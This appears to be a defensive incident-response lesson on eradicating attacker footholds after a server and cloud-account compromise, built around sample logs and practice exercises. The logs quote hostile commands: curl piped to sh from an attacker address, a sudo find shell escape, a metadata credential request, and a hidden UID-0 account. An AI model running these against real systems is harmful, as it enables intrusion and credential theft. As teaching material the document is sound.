## Eradication: Removing Every Foothold

### Advance Organizer

**Where you are:** Chapter 8, Containment, Eradication, and Recovery Decisions (unit 68 of 75).

**What you bring:**

- **Sequencing containment (ch08.it05):** actions have dependencies, so you preserve evidence and cut off the attacker in an order that does not undo itself.
- **Persistence (ch01.it08):** cron jobs, services, and SSH keys outlive the process that created them.
- **API trails (ch02.it06):** an attacker in a cloud account can create keys and change trust, and those changes live outside any host.

**The problem this unit solves:** containment stops the attacker from acting *right now*. **Eradication** removes everything that would let them act *again*.

A **foothold** is anything that lets the attacker run code, prove an identity, or get back in. A **secret** is any value that gives power to whoever holds it, such as a password, an access key, or a private key.

> [!question] Entry Prediction  
> An attacker had root on a cloud web server for 17 minutes. At 03:20 an alert names one malicious file, `/usr/local/bin/.cache-sync`. A responder stops its process and deletes the file.
>
> Name two different ways the attacker might still act an hour later. At least one should not need this server at all.

> [!check]- Answer & Why
>
> - **On the server:** a cron job or service can download the file again, or an added SSH key can let the attacker log straight in.
> - **Without the server:** a cloud access key they created, a trust rule they changed, or a password they copied works from any computer.
>
> **Why:** the file is one *product* of the intrusion. Deleting it undoes none of the other things the attacker changed, and it cannot un-copy anything they read.

---

### Concrete-to-Abstract Model

#### The records

The server is `web-01`. The web application runs as the low-privilege user `www-data` (user ID 33). `sudo` is the program that lets a permitted user run a command as root. All times are UTC on 2026-12-22, and records are trimmed to the fields that matter.

**Process and file events** (eBPF sensor on `web-01`; `euid` 0 means root):

```text
03:02:11 exec  pid=4471 ppid=2210(php-fpm) euid=33 argv=["sh","-c","curl -s http://203.0.113.50/s | sh"]
03:03:40 exec  pid=4502 ppid=4471 euid=0  argv=["sudo","find",".","-exec","/bin/sh",";"]
03:03:41 exec  pid=4504 ppid=4503(find)   euid=0  argv=["/bin/sh"]
03:05:02 write /usr/local/bin/.cache-sync           by=4504 tree
03:05:09 write /etc/systemd/system/cache-sync.service by=4504 tree
03:05:12 exec  pid=4540 ppid=1            euid=0  exe=/usr/local/bin/.cache-sync
03:05:31 write /root/.ssh/authorized_keys           by=4504 tree
03:05:50 write /etc/cron.d/logrotate-extra          by=4504 tree
03:07:12 exec  pid=4561 ppid=4504         euid=0  argv=["cat","/etc/shop/app.env"]
03:08:04 exec  pid=4570 ppid=4504         euid=0  argv=["curl","-s","http://169.254.169.254/latest/meta-data/iam/security-credentials/web-app-role"]
```

The last line asks the instance metadata service for the server's cloud role credentials.

**Encrypted egress flows** (contents hidden, only metadata visible):

```text
03:02:12 web-01 -> 203.0.113.50:80   sni=-                 out=0.4KB in=18KB
03:05:20 web-01 -> 198.51.100.7:443  sni=cdn-sync.example  out=2KB   in=1KB   (repeats about every 60 s)
```

**Cloud API audit log:**

```text
03:11:20 GetCallerIdentity      who=web-app-role      key=ASIA…M4 src=198.51.100.7
03:12:05 AssumeRole             who=web-app-role      key=ASIA…M4 role=deploy-admin issued=ASIA…K7
03:13:44 CreateAccessKey        who=deploy-admin      key=ASIA…K7 user=ci-bot issued=AKIA…Q2
03:14:10 UpdateAssumeRolePolicy who=deploy-admin      key=ASIA…K7 role=deploy-admin added=account 999999999999
03:14:52 GetSecretValue         who=deploy-admin      key=ASIA…K7 secret=shop/prod/db
```

#### The structure

The issued-key linkage (`ASIA…M4` → `ASIA…K7` → `AKIA…Q2`) and the metadata request join the host story to the cloud story.

```mermaid
flowchart TD
    W["Web app flaw"] --> S["Shell as www-data"]
    S -->|"sudo rule on find"| R["Root on web-01"]
    R --> F["Named by alert: .cache-sync"]
    R --> P["Other persistence: service, cron, SSH key"]
    R --> H["Secrets readable on web-01"]
    R --> M["web-app-role credentials"]
    M -->|"AssumeRole"| D["deploy-admin session"]
    D --> K["New ci-bot access key"]
    D --> T["Outside account added to trust policy"]
    D --> C["Secrets readable in cloud"]
```

The alert named **one box**. Eradication must cover all of them.

#### The invariant

A **foothold inventory** is the list of every foothold, each with its supporting evidence or reason and its removal action. You derive it from the timeline and the blast radius:

$$
\text{Removal list} = \text{Changed} \cup \text{Readable} \cup \text{Weaknesses used}
$$

The symbol $\cup$ means "combine these lists."

- **Changed:** everything the attacker created, altered, or left running.
- **Readable:** every secret that any identity they controlled was *able* to read while they controlled it.
- **Weaknesses used:** every flaw or over-broad permission on their path. This is the root cause versus entry point distinction from ch04.it06: closing only the first door leaves the later ones open.

Two removal methods follow.

**Rebuild from known-good** means replacing a compromised system with a fresh one made from sources the attacker could not have altered, such as a clean base image (the starting disk contents for a new server) plus code from version control. You prefer this to cleaning in place when the attacker had root. Root could have changed things your sensor never recorded, because of coverage gaps, lost events, or log tampering.

**Secret rotation scope** is the set of secrets you must replace. *Rotating* means both issuing a new value **and** making the old one stop working. Permissions set the scope. Observed reads tell you which to do first.

---

### Worked -> Faded Practice + Misconception Repair

#### Worked example: `web-01`

**Starting state:** memory and live connections were captured, a disk snapshot was taken, and `web-01` is network-isolated.

**Extra facts** come from the disk snapshot and current configuration. The cron file runs `curl -s http://203.0.113.50/s | sh` every 10 minutes. `deploy-admin` can read all secrets under `shop/prod/` and can write to the bucket that stores release packages.

**Step 1: walk the timeline forward and list what changed.**  
*Why:* a change stays in place until somebody undoes it, whether or not the process that made it is still alive.

| ID | Foothold | Evidence | Removal |
| --- | --- | --- | --- |
| F1 | `.cache-sync` file and running process | 03:05:02, 03:05:12 | Rebuild |
| F2 | `cache-sync.service` | 03:05:09 | Rebuild |
| F3 | SSH key for root | 03:05:31 | Rebuild |
| F4 | Cron job that re-downloads | 03:05:50 | Rebuild |
| F5 | Any unrecorded change made as root | Permission, not observed | Rebuild |
| F6 | `ci-bot` key `AKIA…Q2` | 03:13:44 | Deactivate, then delete; check for sessions issued from it |
| F7 | Outside account in `deploy-admin` trust | 03:14:10 | Remove |
| F8 | Temporary sessions `ASIA…M4`, `ASIA…K7` | 03:11:20, 03:12:05 | Revoke by issue time on both roles |

Notice that `ppid=1` on the 03:05:12 record means an ancestry walk from `.cache-sync` never reaches the web app. Searching only its process tree would miss how it got there.

**Step 2: list the identities the attacker controlled.**  
*Why:* secret scope follows identity. Here they are `www-data`, root on `web-01`, `web-app-role`, and `deploy-admin`. They also hold the new `ci-bot` key.

**Step 3: list what each identity could read.**  
*Why:* a log showing a read proves it happened. A missing log entry proves little, since a shell can read a file without starting any new program, and reading file contents was not being recorded here.

| Secret | Who could read it | Read observed? | Rotation |
| --- | --- | --- | --- |
| Database password | root, `deploy-admin` | Yes | Change it in the database |
| Payment provider key (in `app.env`) | root | Yes | New key, revoke old |
| Login-cookie signing key (in `app.env`) | root | Yes | New key; users log in again |
| Web server's TLS private key (proves the site is genuine) | root | No | New key and certificate; revoke old certificate |
| Password hashes in `/etc/shadow` (can be guessed offline) | root | No | Change those passwords |
| `deploy` user's SSH private key | root | No | New key pair; remove old public key from every host |
| Mail password in a config bucket | `web-app-role` | No (object reads not logged) | New password |
| `shop/prod/payments` and `shop/prod/admin-api` | `deploy-admin` | No | New values, revoke old |

The observed column sets priority. It does not remove rows. Some teams narrow scope when *every* read of a store is logged and that log is known to be intact; this unit uses the conservative default.

The SSH key also opens a question: was it used to reach another host? Search those hosts' login records from 03:07 onward. A hit adds that host, with its own changes and readable secrets, to the inventory.

**Step 4: list the weaknesses used.**

1. The web application flaw that let a request start a shell: patch it.
2. The `sudo` rule letting `www-data` run `find` as root: remove it.
3. The permission for `web-app-role` to assume `deploy-admin`: remove it on both sides (role policy and trust policy).

**Step 5: order the actions.**

1. **One coordinated cloud cutover:** remove F7 and weakness 3, deactivate F6, and revoke sessions issued before the cutover time. *Why together:* any one survivor can be used to create more. Do not wait for temporary credentials to expire.
2. **Build `web-02` from known-good,** with weaknesses 1 to 3 fixed. *Why check the source:* `deploy-admin` could overwrite release packages, and those object writes are data events that were not logged. Build from a reviewed version-control commit instead of trusting the bucket.
3. **Rotate secrets and give new values only to clean systems.** *Why this order:* a new password placed on a compromised host is another stolen password.
4. **Retire `web-01`** once its evidence is secured.
5. **Search the audit log again** after its delivery delay has passed, for every attacker key and address. *Why:* late records can add rows.

#### Faded practice: you complete the inventory

A report server, `rpt-01`, shows this:

```text
09:40:55 sshd  accepted password user=contractor src=192.0.2.44
09:41:30 exec  user=contractor argv=["sudo","-i"]
09:43:02 write /etc/systemd/system/metrics.service                    (euid=0)
09:44:10 exec  argv=["useradd","-o","-u","0","support"]               (euid=0)
09:45:00 exec  argv=["tar","czf","/tmp/k.tgz","/etc/reporting"]       (euid=0)
09:46:12 flow  rpt-01 -> 192.0.2.44:443  out=3.1MB  in=40KB
```

Facts: `/etc/reporting` holds database and mail passwords. `/root/.aws/credentials` holds a long-term access key for user `report-uploader`, and the cloud log shows no unfamiliar use of it. The contractor uses the same password for the company VPN (remote network login).

> [!question] Faded step  
> Two rows are done. Fill A, B, C, and D.
>
| Item | Removal | Why |
| --- | --- | --- |
| `metrics.service` | Rebuild `rpt-01` | Persistence created as root |
| Database password | Rotate | Inside the archived folder |
| A: the `support` account | ? | ? |
| B: the `report-uploader` key | ? | ? |
| C: the `contractor` password | ? | ? |
| D: weaknesses to fix | ? | ? |

> [!check]- Answer & Why
>
> - **A:** the rebuild removes it, and it must not be copied to the new server. `-o -u 0` creates a second account with user ID 0, which is root under an ordinary-looking name. Removing only the service would leave it.
> - **B:** replace the key and disable the old one. It was not in the archive and shows no misuse, but root could read it. "Not used yet" is not "not copied."
> - **C:** disable the account, then reset the password everywhere it works, including the VPN, and end existing VPN sessions. The attacker already knew this password before reaching `rpt-01`.
> - **D:** password-only SSH login reachable from the attacker's address, and unrestricted `sudo` for a contractor. How the password leaked is unknown, so state that as a gap.
>
> Also rotate the **mail password**. The 3.1 MB upload fits theft of the archive, but encryption hides what was sent. Scope does not depend on proving it.

#### Misconception repair: "Delete the malicious file and the intrusion is gone"

Suppose the responder only ran `rm /usr/local/bin/.cache-sync` on `web-01`:

| What is still true | Why |
| --- | --- |
| The program may still be running | Linux keeps a deleted program's contents available while a process is using it |
| The file can come back | The cron job downloads and runs the attacker's script again |
| The attacker can log in | The SSH key is still authorized |
| The cloud account is still theirs | The new key and trust change do not depend on `web-01` |
| Stolen secrets still work | Deleting a file does not change any password or key |
| The attack can be repeated | All three weaknesses remain |

Three related shortcuts fail for connected reasons:

- **Searching other hosts for the file's hash** finds only identical copies. A rebuilt or edited variant has a different hash, so also search for the behavior, such as a new service starting a program from an unusual path.
- **Blocking `198.51.100.7`** leaves a stolen key usable from any other address.
- **Terminating `web-01` immediately** destroys memory evidence and leaves every cloud foothold in place.

---

### Exit Check (Production & Transfer)

A **build runner** is a machine that automatically turns source code into release packages. Here the packages are **container images** (a program bundled with everything it needs to run), stored in a **registry**. `npm install` downloads the third-party code a project depends on, and a downloaded package can run its own script during installation.

```text
14:02:07 exec     host=build-07 pid=3300 user=builder argv=["npm","install"]
14:02:09 exec     pid=3312 ppid=3300 argv=["sh","-c","node setup.js"]
14:02:10 flow     build-07 -> 198.51.100.90:443  out=6KB
14:05:31 cloud    ListRoles        who=ci-deploy  src=198.51.100.90
14:06:02 cloud    CreateAccessKey  who=ci-deploy  user=release-bot  src=198.51.100.90
14:09:44 registry push image=shop-api:4.2  auth=REGISTRY_TOKEN  src=198.51.100.90
```

Facts:

- Installation scripts can see environment variables (settings handed to a running program). These hold `REGISTRY_TOKEN`, `SIGNING_KEY` (stamps images as genuine), and temporary `ci-deploy` credentials.
- User `builder` can use `sudo` without a password.
- The project's **lock file**, which records exact package versions, names the package version that ran `setup.js`.
- Production automatically runs the newest signed image.

> [!question] Exit Check 1: explain the cause  
> A colleague proposes: "Delete that package from `build-07` and block the address. Nothing shows `SIGNING_KEY` being read, so we can keep it."
>
> Explain causally why each of the three parts fails.

> [!check]- Answer & Why
>
> - **Deleting the package** removes the thing that delivered the attack, not its effects: a new cloud key, a pushed image, and copied secrets. With passwordless `sudo`, it could also have changed anything on the runner. The lock file would install the same version again on the next build.
> - **Blocking the address** restricts one route from *your* network or to it. The attacker can use stolen cloud and registry credentials from a different address, directly against those services.
> - **Keeping the signing key** treats missing evidence as evidence of no read. A script reading its own environment produces no file or program event. The script could read the key, so it is in scope. A holder of that key can make a malicious image look genuine to production.

> [!question] Exit Check 2: produce the plan  
> Write the foothold inventory and the removal order. State which images count as known-good.

> [!check]- Answer & Why
>
| Foothold | Removal |
| --- | --- |
| Possibly altered `build-07` | Preserve evidence, isolate, rebuild |
| `release-bot` new key | Deactivate, then delete; check for sessions issued from it |
| `ci-deploy` sessions | Revoke by issue time; close the source that hands them out |
| Anything else `ci-deploy` changed | Find it in the audit log and undo it |
| `REGISTRY_TOKEN` | Revoke and reissue |
| `SIGNING_KEY` | Replace it; production must stop accepting the old key |
| Image `shop-api:4.2` | Quarantine (keep as evidence, block use) |
| Production systems that ran it | Treat each as compromised; inventory and rebuild |
| Weaknesses | Bad package version in the lock file; secrets exposed to install scripts; passwordless `sudo` |
>
> **Order:**
>
> 1. Stop production's automatic updates and pause builds. *Why:* this prevents further spread.
> 2. Preserve evidence from `build-07` and any production system running 4.2.
> 3. In one cutover, revoke the token and sessions, disable the new key, and stop trusting the old signing key. Re-sign the known-good images with the new key so production can still run them.
> 4. Fix the lock file and the two other weaknesses, then build the new runner and give it the new secrets.
> 5. Replace affected production systems, then search the audit and registry logs again for late records.
>
> **Known-good images:** those built before 14:02 whose hash matches a record made before the attack. A signature alone is no longer enough, because the key may be stolen. A name such as `:4.1` is not enough either, because a name can be moved to point at different content. Anything built or pushed from 14:02 onward is rebuilt.

---

### Retention Anchors

**Core primitives**

- **Foothold inventory:** every way the attacker can still act or return, each with evidence or a reason, and a removal action.
- **Rebuild from known-good:** replace from sources the attacker could not alter, with the weaknesses fixed.
- **Secret rotation scope:** every secret readable by any identity the attacker controlled; new value issued *and* old value dead.

**Causal edges**

- A change persists → deleting its creator or one of its files does not undo it.
- A secret was copied → only making it stop working removes its power.
- The attacker had root → unrecorded changes are possible → rebuild instead of clean.
- A new secret reaches a compromised system → it is compromised too.
- One cloud foothold survives → it can create others.

**Boundary conditions**

- An observed read raises priority. A missing read record does not shrink scope on its own.
- "Known-good" fails if the attacker could write to the image, package store, or repository you rebuild from.
- A rebuild cleans a system. It does not revoke copied secrets, remove cloud changes, or vouch for stored data.
- Preserve evidence before you destroy the thing that holds it.
